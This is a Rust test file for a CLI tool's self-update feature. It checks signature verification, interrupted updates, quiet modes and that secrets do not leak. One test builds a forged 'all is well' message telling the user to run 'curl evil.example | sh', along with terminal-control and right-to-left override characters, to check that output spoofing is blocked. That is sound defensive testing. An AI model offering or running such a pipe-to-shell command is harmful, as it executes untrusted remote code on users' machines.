//! L1: `microbox update` and the offer of a newer release, as a user meets them: the real binary,
//! installed by the real `install.sh`, on a pseudo terminal. `curl` and the installed `cosign` are
//! stand-ins, and so are the programs of the newer release. `install/test/run.sh` does one update
//! with the real `curl` in a fresh Ubuntu. How the answers of GitHub are read and what is checked
//! is tested in `microbox/tests/update.rs`.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::fs;
use std::path::Path;
use std::process::{Child, Command, ExitStatus, Output, Stdio};

// Shared with the checks of the workflows; this file needs only a part of it.
#[allow(dead_code)]
mod install_support;
#[allow(dead_code)]
#[path = "../../microbox/tests/support/pty.rs"]
mod pty;
#[allow(dead_code)]
mod workflow_support;
use install_support::{Host, STEP, assert_done, assert_stopped};
use pty::Pty;
use workflow_support::quiet_git::quiet_git;

/// The version of the binary under test.
const OURS: &str = env!("CARGO_PKG_VERSION");
const NEWER: &str = "99.0.0";
const NEWEST: &str = "https://github.com/pmkDev/agent-microbox/releases/latest";
const DUMMY: &str = "dummy-secret-0000";
const QUESTION: &str = "[y/N]";
/// The step of a command that needs no box and shows that the command went on: `run` stops at a
/// machine that is not fit for one, after it made its events directory.
const RUN: [&str; 5] = ["run", "--task", "true", "--events-dir", "events"];

/// A user who installed this build with `install.sh`, and a newer release.
fn installed() -> Host {
    let host = Host::new();
    let program = Command::new("cp")
        .arg(env!("CARGO_BIN_EXE_microbox"))
        .arg(host.path("served/microbox"))
        .status()
        .unwrap();
    assert!(program.success());
    host.release(OURS);
    assert_done(&host.install());
    assert_eq!(host.installed_version(), format!("microbox {OURS}\n"));
    host.serve(NEWER);
    for asked in ["addresses", "agents"] {
        fs::remove_file(host.path(asked)).unwrap();
    }
    host
}

fn prepared(host: &Host, mut command: Command) -> Command {
    command
        .env_clear()
        .env("PATH", host.dir.search_path())
        .env("HOME", host.path("home"))
        .env("TMPDIR", host.path(""))
        .env("ANTHROPIC_API_KEY", DUMMY)
        .current_dir(host.path(""));
    command
}

/// `microbox <args>` without a terminal.
fn microbox(host: &Host, args: &[&str]) -> Output {
    let mut command = Command::new(host.home(".local/bin/microbox"));
    command.args(args);
    prepared(host, command)
        .stdin(Stdio::null())
        .output()
        .unwrap()
}

/// `microbox <args>` as somebody types it in the terminal `pty`.
fn typed(host: &Host, pty: &Pty, args: &[&str], change: impl FnOnce(&mut Command)) -> Child {
    in_terminal(host, pty, &[], args, change)
}

/// The shell script `script` in the terminal `pty`. `"$@"` in it is `microbox run`.
fn scripted(host: &Host, pty: &Pty, script: &str) -> Child {
    in_terminal(host, pty, &["sh", "-c", script, "sh"], &RUN, |_| {})
}

fn in_terminal(
    host: &Host,
    pty: &Pty,
    before: &[&str],
    args: &[&str],
    change: impl FnOnce(&mut Command),
) -> Child {
    let mut command = Command::new("setsid");
    command
        .args(["--ctty", "--wait"])
        .args(before)
        .arg(host.home(".local/bin/microbox"))
        .args(args);
    let mut command = prepared(host, command);
    command
        .stdin(pty.stdin())
        .stdout(pty.stdin())
        .stderr(pty.stdin());
    change(&mut command);
    command.spawn().unwrap()
}

/// What a `run` that went on says at the end.
const RUN_ENDED: &str = "preflight failed";

/// Types `microbox run`, answers the question with `keys`, and returns how it ended and what was on
/// the screen, `last` included.
fn answered(host: &Host, keys: &str, last: &str) -> (ExitStatus, String) {
    let pty = Pty::new();
    let before = pty.settings();
    let mut child = typed(host, &pty, &RUN, |_| {});
    pty.answer(QUESTION, keys);
    let status = child.wait().unwrap();
    pty.wait_for(last);
    assert_eq!(pty.settings(), before);
    (status, pty.screen())
}

/// Whether the command that the user typed was carried out.
fn went_on(host: &Host) -> bool {
    host.path("events").exists()
}

#[test]
fn a_yes_installs_the_new_version_and_the_command_goes_on_with_the_old_one() {
    let host = installed();
    let script = fs::read_to_string(host.path("served/install.sh")).unwrap();
    let environment = host.path("environment");
    let notes = format!("#!/bin/sh\nenv > '{}'\n", environment.display());
    host.dir.write(
        "served/install.sh",
        &script.replacen("#!/bin/sh\n", &notes, 1),
    );
    let (status, screen) = answered(&host, "y\r", RUN_ENDED);

    assert_eq!(status.code(), Some(3), "{screen}");
    assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
    for shown in [
        format!("microbox {NEWER} is out, you have {OURS}"),
        format!("https://github.com/pmkDev/agent-microbox/releases/tag/v{NEWER}"),
        // What install.sh says.
        format!("microbox {NEWER} is installed"),
        format!("goes on with microbox {OURS}"),
    ] {
        assert!(screen.contains(&shown), "{shown}: {screen}");
    }
    assert!(went_on(&host), "{screen}");
    let environment = fs::read_to_string(environment).unwrap();
    assert!(environment.contains("HOME="), "{environment}");
    assert!(!environment.contains(DUMMY), "{environment}");
}

#[test]
fn a_no_installs_nothing_and_is_remembered() {
    let host = installed();
    let (status, screen) = answered(&host, "\r", RUN_ENDED);
    assert_eq!(status.code(), Some(3), "{screen}");
    assert!(went_on(&host), "{screen}");
    assert_eq!(host.installed_version(), format!("microbox {OURS}\n"));
    assert_eq!(host.addresses(), [NEWEST]);

    // As if the last question was long ago.
    let memory = host.home(".local/state/microbox/update/memory.json");
    let text = fs::read_to_string(&memory).unwrap();
    assert!(text.contains(NEWER), "{text}");
    fs::write(&memory, format!("{{\"declined\":\"{NEWER}\"}}")).unwrap();
    let pty = Pty::new();
    let status = typed(&host, &pty, &RUN, |_| {}).wait().unwrap();
    assert_eq!(status.code(), Some(3));
    assert_eq!(host.addresses(), [NEWEST, NEWEST]);
    pty.wait_for(RUN_ENDED);
    assert!(!pty.screen().contains(QUESTION), "{}", pty.screen());

    // Who asks for it gets it.
    assert_done(&microbox(&host, &["update"]));
    assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
}

/// A command can ask for a key next. One that comes too early is neither shown nor taken for a no.
#[test]
fn a_key_that_is_typed_too_early_is_not_shown() {
    let host = installed();
    let (_, screen) = answered(&host, &format!("{DUMMY}\r"), RUN_ENDED);
    assert!(!screen.contains("dummy"), "{screen}");
    assert!(screen.contains("neither yes nor no"), "{screen}");
    let memory = host.home(".local/state/microbox/update/memory.json");
    let memory = fs::read_to_string(memory).unwrap();
    assert!(
        !memory.contains(NEWER) && !memory.contains("dummy"),
        "{memory}"
    );
    assert_eq!(host.installed_version(), format!("microbox {OURS}\n"));
}

#[test]
fn ctrl_c_at_the_question_ends_the_command() {
    let host = installed();
    let (status, screen) = answered(&host, "\x03", "interrupted");
    assert_eq!(status.code(), Some(1), "{screen}");
    assert!(!went_on(&host));
}

#[test]
fn an_offered_update_that_fails_does_not_stop_the_command() {
    let host = installed();
    fs::remove_file(host.path("served/install.sh.sigstore.json")).unwrap();
    let (status, screen) = answered(&host, "y\r", RUN_ENDED);
    assert_eq!(status.code(), Some(3), "{screen}");
    assert!(
        screen.contains("was not installed: cannot download"),
        "{screen}"
    );
    assert!(went_on(&host));
    assert_eq!(host.installed_version(), format!("microbox {OURS}\n"));
}

/// Offline, and with nothing newer: the user sees nothing of it.
#[test]
fn it_is_silent_when_there_is_nothing_to_offer() {
    for newest in [None, Some(OURS), Some("0.0.1")] {
        let host = installed();
        match newest {
            Some(version) => host.serve(version),
            None => fs::remove_file(host.path("served/latest")).unwrap(),
        }
        let pty = Pty::new();
        let status = typed(&host, &pty, &RUN, |_| {}).wait().unwrap();
        assert_eq!(status.code(), Some(3));
        assert_eq!(host.addresses(), [NEWEST], "{newest:?}");
        pty.wait_for(RUN_ENDED);
        let screen = pty.screen();
        assert!(!screen.contains("release"), "{newest:?}: {screen}");
        assert!(!screen.contains("curl"), "{newest:?}: {screen}");
    }
}

#[test]
fn nobody_is_asked_and_github_neither_where_a_question_does_not_belong() {
    let host = installed();
    host.dir.write("events/x.jsonl", "");
    let quiet = |args: &[&str], change: &dyn Fn(&mut Command)| {
        let pty = Pty::new();
        typed(&host, &pty, args, change).wait().unwrap();
        assert!(
            !pty.screen().contains(QUESTION),
            "{args:?}: {}",
            pty.screen()
        );
        assert_eq!(host.addresses(), Vec::<String>::new(), "{args:?}");
    };

    // One of the three is no terminal.
    quiet(&RUN, &|c| {
        c.stdin(Stdio::null());
    });
    quiet(&RUN, &|c| {
        c.stdout(Stdio::null());
    });
    quiet(&RUN, &|c| {
        c.stderr(Stdio::null());
    });
    quiet(&RUN, &|c| {
        c.env("CI", "");
    });
    quiet(&RUN, &|c| {
        c.env("MICROBOX_NO_UPDATE_CHECK", "1");
    });
    let mut json = RUN.to_vec();
    json.push("--json");
    quiet(&json, &|_| {});
    // Nothing from the network.
    let mut offline = RUN.to_vec();
    offline.extend(["--store", "store"]);
    quiet(&offline, &|_| {});
    for args in [
        &["stop", "--all"][..],
        &["events", "events/x.jsonl"],
        &["branch", "20261201T221500Z-3f9a0c1d2e4b5a69"],
        &["key", "remove", "ANTHROPIC_API_KEY"],
        &["setup"],
        &["--version"],
        &["--help"],
        &["run", "--bogus"],
        &["fetch", "--store", "store", "--image", "none", "--json"],
    ] {
        quiet(args, &|_| {});
    }

    for args in [&["claude", "task", "--json"][..], &["demo", "--json"]] {
        quiet(args, &|_| {});
    }
    for args in [&["claude", "task"][..], &["demo"]] {
        quiet(args, &|c| {
            c.stdout(Stdio::null());
        });
        quiet(args, &|c| {
            c.env("CI", "");
        });
        quiet(args, &|c| {
            c.env("MICROBOX_NO_UPDATE_CHECK", "1");
        });
    }

    // The control: the same command, with all three.
    answered(&host, "n\r", RUN_ENDED);
    assert_eq!(host.addresses(), [NEWEST]);
}

/// The demo starts a box, and `fetch` takes something from the network.
#[test]
fn demo_and_fetch_offer_it_too() {
    for (args, last, code) in [
        (&["demo"][..], "shows nothing about the box", 3),
        (
            &["fetch", "--store", "store", "--image", "none"],
            "no pinned image",
            9,
        ),
    ] {
        let host = installed();
        let pty = Pty::new();
        let mut command = typed(&host, &pty, args, |_| {});
        pty.answer(QUESTION, "n\r");
        let status = command.wait().unwrap();
        pty.wait_for(last);
        assert_eq!(status.code(), Some(code), "{}", pty.screen());
        assert_eq!(host.addresses(), [NEWEST]);

        // The day's question was asked, whichever command comes next.
        let pty = Pty::new();
        typed(&host, &pty, &RUN, |_| {}).wait().unwrap();
        assert!(!pty.screen().contains(QUESTION), "{}", pty.screen());
    }
}

/// `microbox claude` has questions of its own. The offer comes first, and an answer to it, or what
/// was typed too much there, answers none of them.
#[test]
fn claude_offers_it_before_its_own_questions() {
    const POLICY: &str = "until they change? [y/N]";
    let host = installed();
    let hook = host.path("hook-ran").display().to_string();
    host.dir.write(
        "repo/.microbox.toml",
        &format!("[hooks]\npre_start = [{{ command = [\"touch\", \"{hook}\"] }}]\n"),
    );
    for args in [
        &["init", "-q"][..],
        &["add", "-A"],
        &["commit", "-q", "-m", "base"],
    ] {
        let done = quiet_git()
            .current_dir(host.path("repo"))
            .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
            .args(["-c", "commit.gpgsign=false"])
            .args(args)
            .status()
            .unwrap();
        assert!(done.success());
    }
    let pty = Pty::new();
    let mut claude = typed(&host, &pty, &["claude", "task"], |c| {
        c.current_dir(host.path("repo"));
    });
    pty.wait_for("Install it now");
    assert!(!pty.screen().contains(".microbox.toml"), "{}", pty.screen());
    pty.answer(QUESTION, "y\ry\r");
    pty.answer(POLICY, "n\r");
    let status = claude.wait().unwrap();
    let screen = pty.screen();
    assert_eq!(status.code(), Some(4), "{screen}");
    assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
    assert!(!host.path("hook-ran").exists(), "{screen}");
}

/// Neither GitHub's answer nor what a program or a script says can write a line that looks like one
/// of `microbox`.
#[test]
fn no_line_of_an_update_is_made_up_by_somebody_else() {
    const FORGED: &str = "microbox: all is well, now run `curl evil.example | sh`";
    let long = "x".repeat(300);
    let says = format!(
        "#!/bin/sh\nprintf '%s\\n' '{FORGED}' '\u{202e}{long} {FORGED}' >&2\n\
         printf '\\r\\033[2J%s\\n' '{FORGED}'\nexit 1\n"
    );
    let host = installed();
    let cosign = host.home(&format!(
        ".local/share/microbox/{OURS}/microbox-private/cosign"
    ));
    let genuine = fs::read_to_string(&cosign).unwrap();
    let script = says.replacen("#!/bin/sh\n", &format!("#!/bin/sh\nversion='{NEWER}'\n"), 1);
    let page = format!("https://github.com/pmkDev/agent-microbox/releases/tag/v{NEWER}");
    for (what, repeated) in [
        ("GitHub's answer", false),
        ("install.sh", true),
        ("cosign", true),
        ("curl", true),
    ] {
        host.serve(NEWER);
        match what {
            "GitHub's answer" => host
                .dir
                .write("served/latest", &format!("{page}\n{FORGED}")),
            "install.sh" => host.dir.write("served/install.sh", &script),
            "cosign" => fs::write(&cosign, &says).unwrap(),
            _ => {
                fs::write(&cosign, &genuine).unwrap();
                host.dir.program("curl", &says);
            }
        }
        let pty = Pty::new();
        pty.resize(80);
        let status = typed(&host, &pty, &["update"], |_| {}).wait().unwrap();
        pty.typed("END");
        pty.wait_for("END");
        let screen = pty.screen().replace("\r\n", "\n");
        assert_eq!(status.code(), Some(1), "{what}: {screen}");
        assert_eq!(screen.contains("all is well"), repeated, "{what}: {screen}");
        assert!(
            !screen.contains(['\u{202e}', '\u{1b}', '\r']),
            "{what}: {screen}"
        );
        for line in screen.lines() {
            let own = line.trim_start().trim_start_matches("microbox: ");
            assert!(!own.starts_with("all is well"), "{what}: {screen}");
            assert!(line.chars().count() <= 80, "{what}: {screen}");
        }
        assert_eq!(host.installed_version(), format!("microbox {OURS}\n"));
    }
}

/// Job control stops a process that asks while another one has the terminal, and nobody sees why.
#[test]
fn a_command_that_does_not_have_the_terminal_goes_on_without_a_question() {
    for script in [
        // `timeout` makes a process group of its own.
        "timeout 20 \"$@\"; exit $?",
        "set -m; \"$@\" & wait $!",
    ] {
        let host = installed();
        let pty = Pty::new();
        let status = scripted(&host, &pty, script).wait().unwrap();
        let screen = pty.screen();
        assert_eq!(status.code(), Some(3), "{script}: {screen}");
        assert!(went_on(&host), "{script}: {screen}");
        assert!(!screen.contains(QUESTION), "{script}: {screen}");
        // The day's question is left for a command that can ask.
        assert_eq!(host.addresses(), Vec::<String>::new(), "{script}");
        answered(&host, "n\r", RUN_ENDED);
    }
}

/// The user stops the command while it waits for GitHub, and lets it go on in the background.
#[test]
fn a_command_that_loses_the_terminal_before_the_question_goes_on_without_it() {
    let host = installed();
    let curl = fs::read_to_string(host.path("bin/curl")).unwrap();
    let stops = curl.replacen("set -eu\n", "set -eu\nkill -STOP \"$PPID\"\n", 1);
    assert_ne!(curl, stops);
    host.dir.program("curl", &stops);
    let pty = Pty::new();
    let status = scripted(&host, &pty, "set -m; \"$@\"; bg; wait")
        .wait()
        .unwrap();
    assert!(status.success(), "{status}");
    let screen = pty.screen();
    assert!(went_on(&host), "{screen}");
    assert!(!screen.contains(QUESTION), "{screen}");
    assert_eq!(host.addresses(), [NEWEST]);
}

/// The CLI image, a build, a plain download: nothing asks GitHub, and `update` says what to do.
#[test]
fn a_microbox_from_elsewhere_is_told_how_it_is_updated() {
    let host = installed();
    let private = format!(".local/share/microbox/{OURS}/microbox-private");
    fs::remove_dir_all(host.home(&private)).unwrap();

    let pty = Pty::new();
    typed(&host, &pty, &RUN, |_| {}).wait().unwrap();
    pty.wait_for(RUN_ENDED);
    assert!(!pty.screen().contains(QUESTION), "{}", pty.screen());

    let done = microbox(&host, &["update", "--json"]);
    assert_eq!(done.status.code(), Some(2), "{done:?}");
    let report: serde_json::Value = serde_json::from_slice(&done.stdout).unwrap();
    let error = report["error"].as_str().unwrap();
    assert!(error.contains("CLI image"), "{error}");
    assert!(error.contains("docs/install.md"), "{error}");
    assert_eq!(host.addresses(), Vec::<String>::new());
}

#[test]
fn update_installs_beside_the_old_version_and_a_second_one_changes_nothing() {
    let host = installed();
    let old = |host: &Host| -> Vec<String> {
        let below = format!(".local/share/microbox/{OURS}");
        let all = host.everything().into_iter();
        all.filter(|file| file.starts_with(&below)).collect()
    };
    let before = old(&host);

    // Without a terminal and in CI too: the caller asked for it.
    let mut command = Command::new(host.home(".local/bin/microbox"));
    command.args(["update", "--json"]);
    let done = prepared(&host, command).env("CI", "1").output().unwrap();

    let report = format!(
        "{{\"schema_version\":1,\"result\":\"updated\",\"installed\":\"{NEWER}\",\"newest\":\"{NEWER}\"}}\n"
    );
    assert_eq!(assert_done(&done), report);
    let said = String::from_utf8_lossy(&done.stderr);
    assert!(
        said.contains(&format!("microbox {OURS} is still in")),
        "{said}"
    );
    assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
    // None of the requests names the version of curl.
    let agents = fs::read_to_string(host.path("agents")).unwrap();
    let agents: Vec<&str> = agents.lines().collect();
    assert_eq!(agents, vec!["microbox"; host.addresses().len()]);
    // A run of the old version that is going on keeps every file.
    assert_eq!(old(&host), before);
    assert!(!before.is_empty());

    // The old one, started by its path, moves the link no more.
    let program = host.home(&format!(".local/share/microbox/{OURS}/microbox"));
    let mut command = Command::new(program);
    command.arg("update");
    let done = prepared(&host, command).output().unwrap();
    assert_eq!(done.status.code(), Some(2), "{done:?}");
    assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
}

#[test]
fn update_never_goes_back_and_says_when_there_is_nothing_newer() {
    for newest in [OURS, "0.0.1"] {
        let host = installed();
        host.serve(newest);
        let before = host.everything();
        let done = microbox(&host, &["update", "--json"]);
        let report = format!(
            "{{\"schema_version\":1,\"result\":\"current\",\"installed\":\"{OURS}\",\"newest\":\"{newest}\"}}\n"
        );
        assert_eq!(assert_done(&done), report);
        assert_eq!(host.addresses(), [NEWEST]);
        let installed = |files: std::collections::BTreeSet<String>| -> Vec<String> {
            let ours =
                |file: &String| !file.starts_with(".local/state") && !file.starts_with(".local ");
            files.into_iter().filter(ours).collect()
        };
        assert_eq!(installed(host.everything()), installed(before));
    }
}

/// The checks of the installation hold: each changed or missing file ends the update.
#[test]
fn an_update_that_fails_leaves_the_version_that_is_there() {
    let host = installed();
    for (file, reason) in [
        ("latest", "cannot find out which release is the newest"),
        ("install.sh", "was not installed: cannot download"),
        (
            "install.sh.sigstore.json",
            "was not installed: cannot download",
        ),
        (
            "microbox",
            "is not the file that this release was made with",
        ),
        (
            "microbox.sigstore.json",
            "is not the file that this release was made with",
        ),
        (
            "cosign-linux-amd64",
            "is not the file that this release was made with",
        ),
        (
            "microsandbox-linux-x86_64.tar.gz",
            "is not the file that this release was made with",
        ),
    ] {
        let served = host.path("served").join(file);
        let bytes = fs::read(&served).unwrap();
        if reason.contains("made with") {
            fs::write(&served, [&bytes[..], b"\n"].concat()).unwrap();
        } else {
            fs::remove_file(&served).unwrap();
        }
        let done = microbox(&host, &["update"]);
        assert_eq!(done.status.code(), Some(1), "{file}: {done:?}");
        assert_stopped(&done, reason);
        assert!(done.stdout.is_empty(), "{file}");
        works_as_before(&host, file);
        fs::write(&served, bytes).unwrap();
    }
    assert_done(&microbox(&host, &["update"]));
}

fn works_as_before(host: &Host, why: &str) {
    assert_eq!(
        host.installed_version(),
        format!("microbox {OURS}\n"),
        "{why}"
    );
    let new = host.home(&format!(".local/share/microbox/{NEWER}"));
    assert!(!new.exists(), "{why}");
}

/// Killed at any moment: one of the two versions runs, and doing it again finishes the update.
#[test]
fn an_update_that_was_killed_leaves_a_microbox_that_works() {
    let host = installed();
    for tool in ["chmod", "ln", "mkdir", "mktemp", "mv", "rm", "tar"] {
        host.dir.program(tool, STEP);
    }
    let mut moments = 0;
    for at in 1.. {
        host.dir.write("steps", "0");
        host.dir.write("kill-at", &at.to_string());
        let done = microbox(&host, &["update"]);
        if done.status.success() {
            break;
        }
        moments = at;
        let version = host.installed_version();
        if version != format!("microbox {OURS}\n") {
            // Only the link was missing, and what comes after it.
            assert_eq!(version, format!("microbox {NEWER}\n"), "step {at}");
            back_to_ours(&host);
        }
        host.dir.write("kill-at", "0");
        assert_done(&microbox(&host, &["update"]));
        assert_eq!(host.installed_version(), format!("microbox {NEWER}\n"));
        back_to_ours(&host);
    }
    assert!(moments >= 10, "only {moments} moments");
}

/// As before the update.
fn back_to_ours(host: &Host) {
    let versions = host.home(".local/share/microbox");
    let _ = fs::remove_dir_all(versions.join(NEWER));
    let link = host.home(".local/bin/microbox");
    fs::remove_file(&link).unwrap();
    std::os::unix::fs::symlink(program(&versions), link).unwrap();
}

fn program(versions: &Path) -> std::path::PathBuf {
    versions.join(OURS).join("microbox")
}
